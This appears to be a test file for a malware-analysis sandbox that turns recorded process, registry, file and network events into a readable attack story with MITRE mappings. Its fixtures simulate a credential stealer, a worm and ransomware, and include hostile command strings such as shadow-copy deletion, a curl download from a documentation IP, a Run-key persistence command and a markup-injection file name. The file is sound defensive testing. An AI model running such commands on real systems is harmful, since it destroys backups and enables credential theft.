from __future__ import annotations

import re

from fastapi.testclient import TestClient

from localrun.db import SessionLocal
from localrun.detection import analyze
from localrun.detection.behaviors import BEHAVIOR_SPECS
from localrun.detection.correlations import CORRELATION_SPECS
from localrun.detection.mitre import RULE_TECHNIQUES, TECHNIQUES
from localrun.detection.reporting import build_report, render_markdown
from localrun.detection.rules import SPECS
from localrun.detection.story import BEAT_BY_RULE, RULES_WITHOUT_SENTENCE
from localrun.main import app
from localrun.seed import stealer_demo_events

from test_detection import benign_events, create_analysis, event, suspicious_events

ALL_RULES = set(SPECS) | set(BEHAVIOR_SPECS) | set(CORRELATION_SPECS) | {"YARA_MATCH"}


def result_for(name: str, rows, root_pid: int | None = None):
    analysis_id = create_analysis(name, rows)
    with SessionLocal() as db:
        if root_pid:
            from localrun.models import Analysis
            db.get(Analysis, analysis_id).root_process_pid = root_pid
            db.commit()
        return analyze(db, analysis_id)


def sentences(result) -> list[str]:
    return [f"{step.offset_label} {step.sentence}" for step in result.story.steps]


def test_every_rule_has_a_sentence_and_a_mitre_decision():
    assert set(BEAT_BY_RULE) | RULES_WITHOUT_SENTENCE == ALL_RULES
    assert not set(BEAT_BY_RULE) & RULES_WITHOUT_SENTENCE
    assert set(RULE_TECHNIQUES) == ALL_RULES
    for techniques in RULE_TECHNIQUES.values():
        assert set(techniques) <= set(TECHNIQUES)


def test_stealer_demo_reads_as_a_story():
    story = result_for("story-demo", stealer_demo_events(), 5120).story
    lines = [f"{step.offset_label} {step.sentence}" for step in story.steps]
    assert lines == [
        "00:00 GamepadBridgeSetup.exe ran from the Downloads folder",
        "00:02 powershell.exe ran an encoded command in a hidden window, started by GamepadBridgeSetup.exe",
        "00:06 padhelper.exe ran from AppData, 2 s after powershell.exe created it",
        "00:08 padhelper.exe set itself to start when the user signs in (Run key “GamepadBridge”)",
        "00:09 padhelper.exe registered the scheduled task “GamepadBridgeUpdate”",
        "00:09 powershell.exe ran a command to exclude C:\\Users\\labuser\\AppData\\Roaming\\GamepadBridge from Microsoft Defender scans, started by padhelper.exe",
        "00:10 padhelper.exe ran 5 commands that describe the computer and its users within 1 s (whoami, systeminfo, ipconfig, tasklist, net user)",
        "00:12 padhelper.exe read saved Chrome passwords, cookies, and encryption key",
        "00:13 padhelper.exe read saved Firefox passwords and encryption key",
        "00:14 padhelper.exe read Discord sign-in files",
        "00:14 padhelper.exe read Telegram sign-in files",
        "00:14 padhelper.exe read Steam sign-in files",
        "00:15 padhelper.exe read MetaMask wallet files",
        "00:17 padhelper.exe connected to gamepad-update.invalid (203.0.113.50:8443) 6 times, about every 10 s, 2 s after reading saved sign-in data",
        "01:11 padhelper.exe connected to the Telegram bot service at api.telegram.org (203.0.113.60:443)",
        "01:15 padhelper.exe deleted GamepadBridgeSetup.exe 75 s after it started",
    ]
    assert story.headline == (
        "GamepadBridgeSetup.exe and the processes it started dropped and ran padhelper.exe, "
        "ran a command to add a Microsoft Defender exclusion, added 2 autostart entries, "
        "read saved Chrome and Firefox passwords plus Discord, Telegram, Steam, and MetaMask data, "
        "and connected to gamepad-update.invalid and api.telegram.org."
    )
    assert all(step.techniques for step in story.steps)


def test_story_never_claims_more_than_the_evidence():
    result = result_for("story-honest", stealer_demo_events(), 5120)
    findings = {item.id: item for item in result.findings}
    text = " ".join([result.story.headline, *(step.sentence for step in result.story.steps)]).lower()
    assert not re.search(r"\b(stole|steal|stolen|exfiltrat\w*|uploaded|infected|malware|hacked)\b", text)
    for step in result.story.steps:
        assert step.finding_ids and all(value in findings for value in step.finding_ids)
        known = {event_id for value in step.finding_ids for event_id in findings[value].event_ids}
        assert step.event_ids and set(step.event_ids) <= known
    # Sending browser data was never observed, so Exfiltration must not appear.
    assert "Exfiltration" not in {column["tactic"] for column in result.story.matrix}
    credentials = next(step for step in result.story.steps if step.kind == "credentials")
    assert "does not show what was copied" in (credentials.note or "")


def test_matrix_contains_only_observed_techniques():
    story = result_for("story-matrix", stealer_demo_events(), 5120).story
    in_steps = {item["id"] for step in story.steps for item in step.techniques}
    in_matrix = {item["id"] for column in story.matrix for item in column["techniques"]}
    assert in_matrix == in_steps
    assert [column["tactic"] for column in story.matrix] == ["Execution", "Persistence", "Stealth", "Defense Impairment", "Credential Access", "Discovery", "Collection", "Command and Control"]
    step_ids = {step.id for step in story.steps}
    assert all(set(item["step_ids"]) <= step_ids for column in story.matrix for item in column["techniques"])


def test_office_chain_names_who_started_the_shell():
    lines = sentences(result_for("story-office", suspicious_events()))
    assert any("powershell.exe ran an encoded command, started by winword.exe, an Office program" in line for line in lines)
    assert any("updater.exe ran from AppData, 1 s after powershell.exe created it" in line for line in lines)


def test_quiet_capture_has_no_story():
    rows = benign_events()[:3]
    story = result_for("story-quiet", rows).story
    assert story.steps == [] and story.matrix == []
    assert story.headline == "No suspicious behavior was found in 3 recorded events."


def test_run_key_wording_only_says_itself_when_the_data_proves_it():
    path = r"C:\Users\analyst\AppData\Roaming\tool.exe"
    key = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
    rows = [
        event(0, "process", "create", pid=10, name="tool.exe", path=path, target=path),
        event(1, "registry", "modify", pid=10, name="tool", target=key, detail='{"value_name":"Tool"}'),
    ]
    lines = sentences(result_for("story-runkey", rows))
    assert "00:01 tool.exe set a program to start when the user signs in (Run key “Tool”)" in lines


def test_many_destinations_and_ransomware_collapse_into_single_steps():
    path = r"C:\Users\analyst\AppData\Local\Temp\lock.exe"
    rows = [event(0, "process", "create", pid=20, name="lock.exe", path=path, target=path)]
    rows += [event(1 + index, "network", "connect", pid=20, name="lock.exe", dst_ip=f"203.0.113.{index + 1}", dst_port=443, protocol="tcp") for index in range(9)]
    rows += [event(20 + index / 4, "file", "rename", pid=20, name="lock.exe", target=rf"C:\Users\analyst\Documents\d{index % 5}\file{index}.locked") for index in range(30)]
    story = result_for("story-ransom", rows).story
    network = [step for step in story.steps if step.kind == "network"]
    assert len(network) == 1 and "connected to 9 addresses" in network[0].text
    impact = next(step for step in story.steps if step.kind == "impact")
    assert re.fullmatch(r"changed \d+ files in \d+ folders within \d+ s and renamed \d+ of them to \.locked", impact.text)
    assert "were not checked" in (impact.note or "")


def test_injection_worm_and_command_steps_have_wording():
    digest = "e" * 64
    rows = [
        event(0, "process", "create", pid=30, ppid=1, name="worm.exe", path=r"C:\Users\a\Downloads\worm.exe", sha256=digest),
        event(1, "injection", "remote_thread", pid=30, name="worm.exe", target="explorer.exe", detail='{"target_pid": 1500, "target_image": "C:\\\\Windows\\\\explorer.exe"}'),
        event(2, "injection", "process_access", pid=30, name="worm.exe", target="lsass.exe", detail='{"target_pid": 612, "target_image": "lsass.exe", "granted_access": "0x1410"}'),
        event(3, "file", "create", pid=30, name="worm.exe", target=r"E:\worm.exe", sha256=digest),
        event(4, "file", "create", pid=30, name="worm.exe", target=r"E:\autorun.inf"),
        event(5, "process", "create", pid=31, ppid=30, name="vssadmin.exe", path=r"C:\Windows\System32\vssadmin.exe", target="vssadmin delete shadows /all /quiet"),
        event(6, "process", "create", pid=32, ppid=30, name="curl.exe", path=r"C:\Windows\System32\curl.exe", target="curl http://203.0.113.9/a"),
    ]
    result = result_for("story-mixed", rows)
    lines = sentences(result)
    assert "00:01 worm.exe started a thread inside explorer.exe" in lines
    assert "00:02 worm.exe opened lsass.exe with permission to read its memory" in lines
    assert "00:03 worm.exe wrote a copy of the sample to drive E: as worm.exe" in lines
    assert "00:04 worm.exe created autorun.inf on drive E:" in lines
    assert any("vssadmin.exe ran a command to delete Windows shadow copies" in line for line in lines)
    by_text = {step.text: step for step in result.story.steps}
    assert [item["id"] for item in by_text["opened lsass.exe with permission to read its memory"].techniques] == ["T1003.001"]
    curl = next(step for step in result.story.steps if step.process_name == "curl.exe")
    assert "ran a command to download a file" in curl.text and "not recorded" in (curl.note or "")


def test_story_api_evidence_lookup_and_report():
    analysis_id = create_analysis("story-api", stealer_demo_events())
    other_id = create_analysis("story-api-other", benign_events())
    with TestClient(app) as client:
        triage = client.get(f"/api/analyses/{analysis_id}/triage").json()
        assert triage["story"] == client.get(f"/api/analyses/{analysis_id}/story").json()
        step = next(item for item in triage["story"]["steps"] if item["kind"] == "credentials")
        ids = ",".join(str(value) for value in step["event_ids"])
        rows = client.get(f"/api/analyses/{analysis_id}/events", params={"ids": ids}).json()
        assert [row["id"] for row in rows] == step["event_ids"]
        assert {row["action"] for row in rows} == {"open_sensitive"}
        # IDs of another analysis are not served, and malformed lists are refused.
        assert client.get(f"/api/analyses/{other_id}/events", params={"ids": ids}).json() == []
        assert client.get(f"/api/analyses/{analysis_id}/events", params={"ids": "1;drop"}).status_code == 422
        markdown = client.get(f"/api/analyses/{analysis_id}/report", params={"format": "markdown"}).text
    assert markdown.index("## What happened") < markdown.index("**Verdict:**")
    assert "| 00:12 | **padhelper.exe** (PID 5608) read saved Chrome passwords" in markdown
    assert "T1555.003 Credentials from Web Browsers" in markdown
    assert "gamepad-update.invalid" not in markdown and "203.0.113.50" not in markdown


def test_sample_controlled_names_cannot_inject_markup_into_the_report():
    name = "a](http://x.invalid)<img src=x>|`.exe"
    path = r"C:\Users\analyst\AppData\Local\Temp" + "\\" + name
    rows = [event(0, "process", "create", pid=40, name=name, path=path, target=path)]
    result = result_for("story-markup", rows)
    section = render_markdown(build_report("x", 1, result)).split("**Verdict:**")[0]
    assert "](http" not in section.replace("\\]", "") and "<img" not in section.replace("\\<", "")


def test_one_reg_command_is_one_autostart_entry():
    line = r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Demo /d notepad.exe /f"
    rows = [
        event(1, "process", "create", pid=50, name="setup.exe", path=r"C:\Users\lab\Downloads\setup.exe", target="setup.exe", detail='{"signed":false}'),
        event(2, "process", "create", pid=51, ppid=50, name="reg.exe", path=r"C:\Windows\System32\reg.exe", target=line),
    ]
    only_command = result_for("story-reg-command", rows, 50)
    assert "added an autostart entry" in only_command.story.headline and any("ran a command to add a program to startup" in text for text in sentences(only_command))
    value = event(2.1, "registry", "modify", pid=51, name="reg", target=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", detail='{"value_name":"Demo","data":"notepad.exe"}')
    both = result_for("story-reg-both", [*rows, value], 50)
    assert "added an autostart entry" in both.story.headline
    assert [text for text in sentences(both) if "start" in text and "reg.exe" in text] == [text for text in sentences(both) if "Run key" in text]
